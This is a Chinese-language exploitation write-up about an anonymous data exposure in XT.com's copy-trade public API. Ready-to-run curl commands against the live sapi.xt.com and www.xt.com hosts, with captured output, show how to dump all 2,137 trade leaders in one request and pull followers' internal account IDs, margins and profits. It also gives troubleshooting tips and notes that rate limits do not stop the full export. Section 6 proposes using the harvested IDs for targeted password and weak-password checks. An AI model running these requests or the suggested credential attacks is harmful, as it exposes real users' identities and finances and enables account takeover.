# XT.com sapi.xt.com 独立分发 copy-trade public 面匿名全量导出

## 0. 背景与前置

- 入口主机：`https://sapi.xt.com`（独立 CloudFront 分发，CNAME 指向自有 `*.cloudfront.net` 域）。
- 反代到与 `www.xt.com/sapi/v4` **相同的 copy-trade 后端**，因此行为一致、字段一致。
- 零账号、零 Cookie、零 token。只需能直连 443。
- 执行机有系统/平台代理时必须 `curl --noproxy '*'`，否则常见代理拦截页 502 / 改写 body → 全阴性假结论。
- 请求头带 `device: web`（与 App/网页客户端一致）；只读 GET，串行 ≥1s。

## 1. 单发定性：`limit=-1` 全量导出带单员

```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" -H 'device: web' \
  'https://sapi.xt.com/v1/copy-trade-account/public/copy-trade/leader-list-v2?limit=-1' \
  -o ll.json

python3 - <<'PY'
import json
d = json.load(open('ll.json'))
print('rc=', d.get('rc'), 'mc=', d.get('mc'))
it = d['result']['items']
print('items=', len(it))
print(json.dumps(it[0], ensure_ascii=False)[:400])
PY
```

实测回显（节选）：

```
HTTP/2 200   content-type: application/json   1867690 bytes
{"rc":0,"mc":"SUCCESS","ma":[],"result":{"hasPrev":false,"hasNext":true,"items":[
 {"accountId":"4612535446598197798","aid":8952712724753,"nickName":"wocc.ir","level":1,
  "days":7,"income":"-8.9392996","winRate":"0","followerCount":0,
  "maxFollowerSize":500,"equity":null,"displayEquity":false,"tradeDays":163,
  "firstTradeTime":1781016994405, ...}, ...]}}
items = 2137
```

判据：`rc==0` 且 `result.items` 长度达到千级、单响应 1.8MB 量级。这就是「一次匿名请求拿全表」，不再需要翻页。

## 2. 任意带单员的跟随者列表（他人 accountId + 跟单保证金/收益）

```bash
curl -sS --noproxy '*' -A "$ARTEX_UA" -H 'device: web' \
  'https://sapi.xt.com/v1/copy-trade-account/public/copy-trade/leader-followers?accountId=4612447642751002726&limit=10'
```

实测回显：

```
HTTP/2 200  1161 bytes
{"rc":0,"mc":"SUCCESS","result":{"items":[
 {"id":"1247","pageId":1,"accountId":7512397447205,"followerName":"XTUSER-AVZkJh2m",
  "followMargin":"247.641442","followProfit":"3.90657728","followProfitRate":"0.0157","days":571},
 {"id":"2229","accountId":8458118955208,"followMargin":"0", ...}]}}
```

要点：`accountId` 是**平台内部账户 ID**，`followMargin/followProfit` 是真实资金与收益。

## 3. 收益统计 / 收益曲线 / 交易对清单

```bash
curl -sS --noproxy '*' -H 'device: web' \
  'https://sapi.xt.com/v1/copy-trade-balance/public/copy-trade/leader-stats?accountId=4612248976979114374'

curl -sS --noproxy '*' -H 'device: web' \
  'https://sapi.xt.com/v1/copy-trade-market/public/copy-trade/leader-income-chart?accountId=<id>'

curl -sS --noproxy '*' -H 'device: web' \
  'https://sapi.xt.com/v1/copy-trade-market/public/copy-trade/symbol'
```

实测：

- `leader-stats` → 200 / 415B：`{"recentRate":"-0.1142","totalEarnings":"-11.137854","maxRetraction":0.1142,"winRate":"0","tradeDays":22,"lastTradeTime":...}`
- `leader-income-chart` → 200：`[{"amount":"-0.550773","time":1794441600000}, ...]`
- `symbol` → 200 / 2961B：全量 `symbolId/symbol` 清单

## 4. 阴性 / 对照（必须做，否则容易误报）

| 请求 | 结果 | 说明 |
|---|---|---|
| `GET /v1/zznotexist/public/copy-trade/x` | 404，83B，`{"rc":1,"mc":"API not found, Please check the documentation"}` | 路由确实存在边界，非通配全放行 |
| `leader-stats?accountId=111111111111` | 200，413B，各字段全 null | 排除「任何值都返回数据」 |
| `leader-detail?accountId=111111111111` | 200，331B，全 null | 同上 |
| `leader-income-chart?accountId=111111111111` | 200，`result: []` | 同上 |
| `leader-followers?accountId=111111111111` | 200，`result: null` | 同上 |
| `GET /v1/copy-trade-account/private/copy-trade/leader-list-v2` | 200，46B，`{"rc":1,"mc":"AUTH_001"}` | **private 面门控正常**，问题只在 public 面 |

## 5. 交叉验证：同后端、非单机差异

把同一路径的主机换成主站并把前缀 `/v1/` 换成 `/sapi/v4/`：

```bash
curl -sS --noproxy '*' -H 'device: web' \
  'https://www.xt.com/sapi/v4/account/public/copy-trade/leader-list-v2?limit=-1' -o ll2.json
md5sum ll.json ll2.json
```

实测：两边同为 2137 条 / 1867690B，响应逐字节一致 → 证明是 copy-trade 后端行为，sapi 分发既没引入额外字段，也没修复既有匿名暴露。

## 6. 影响面与后续用法

- 单请求即拿到 2137 个带单员的 `accountId / nickName / income / followerCount / tradeDays` 等，等于平台带单业务用户名录 + 资金画像。
- 以名录里的 `accountId` 逐个打 `leader-followers`，可继续拿跟随者的内部 `accountId` 与跟单保证金/收益 → 用户账户身份与仓位规模清单。
- 这些 `accountId` 可直接作为后续定向口令验证 / 弱口令反查的账号清单输入（注意授权边界与频控）。

## 7. 失败时的常见原因

1. `403` / `0 字节`：缺 `device: web`，或走了本机/平台代理 → 加 `--noproxy '*'`。
2. `limit=-1` 返回空：服务端版本差异，退回游标分页（`id`/`direction`/`limit`）。
3. 只测 `/private/` 得到 401 就判「已修复」→ 错，public 面才是问题面。
4. 用 `pageNum/pageSize` 之类的参数：本后端不认，真实分页参数是 `limit`（`-1` = 全量）。
5. 看到 `x-ratelimit-burst-capacity: 20` / `replenish-rate: 2` 就以为能挡住：单次 `limit=-1` 已能全量导出，边缘限流不影响。